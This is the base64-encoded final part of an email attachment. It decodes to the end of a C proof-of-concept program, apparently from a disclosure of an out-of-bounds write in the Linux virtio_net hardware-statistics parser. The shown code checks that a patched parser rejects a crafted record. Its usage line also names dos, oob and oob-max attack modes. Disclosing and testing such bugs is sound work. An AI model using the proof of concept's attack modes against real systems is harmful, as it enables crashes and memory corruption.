MHg0MTQxNDE0MTQxNDE0MTQxVUxMLCAweDQxNDE0MTQxNDE0MTQxNDFVTEwsCgkJCQkgICAgICAg
MHg0MTQxNDE0MTQxNDE0MTQxVUxMLCAweDQxNDE0MTQxNDE0MTQxNDFVTEwgfTsKCQkJcHV0X3Jl
Y29yZChyZXBseSwgUkVQTFlfVFhfQkFTSUMsIDQwLCA1LCB2YWwsIDQpOwoJCX0KCQlmb3IgKGkg
PSAwOyBpIDwgc3NldDsgKytpKQoJCQlkYXRhW2ldID0gMHhBQUFBQUFBQUFBQUFBQUFBVUxMOwoJ
CV9fdmlydG5ldF9nZXRfaHdfc3RhdHNfZml4ZWQoJnZpLCAmY3R4LCByZXBseSwgcmVzX3NpemUp
OwoJCWZvciAoaSA9IDA7IGkgPCBzc2V0OyArK2kpIHsKCQkJaWYgKGRhdGFbaV0gIT0gMHhBQUFB
QUFBQUFBQUFBQUFBVUxMKSB7CgkJCQlwcmludGYoIltGQUlMXSBmaXhlZCBwYXJzZXIgd3JvdGUg
dG8gb3V0cHV0IGVudHJ5ICVsdVxuIiwgaSk7CgkJCQlyZXR1cm4gMTsKCQkJfQoJCX0KCQlwcmlu
dGYoIltQQVNTXSBwYXRjaGVkIHBhcnNlcjogdnFfaW5kZXg9NSByZWNvcmQgcmVqZWN0ZWQsIGFs
bCAlbHUgb3V0cHV0IGVudHJpZXMgdW50b3VjaGVkXG4iLAoJCSAgICAgICBzc2V0KTsKCgl9IGVs
c2UgewoJCWZwcmludGYoc3RkZXJyLCAidXNhZ2U6IHBvYyBiZW5pZ258ZG9zfG9vYnxvb2ItbWF4
fGZpeGVkIFtjdXJyX3F1ZXVlX3BhaXJzXVxuIik7CgkJcmV0dXJuIDE7Cgl9CgoJZnJlZShyZXBs
eSk7CglmcmVlKGRhdGEpOwoJcmV0dXJuIDA7Cn0K
--000000000000b68c980663483555--
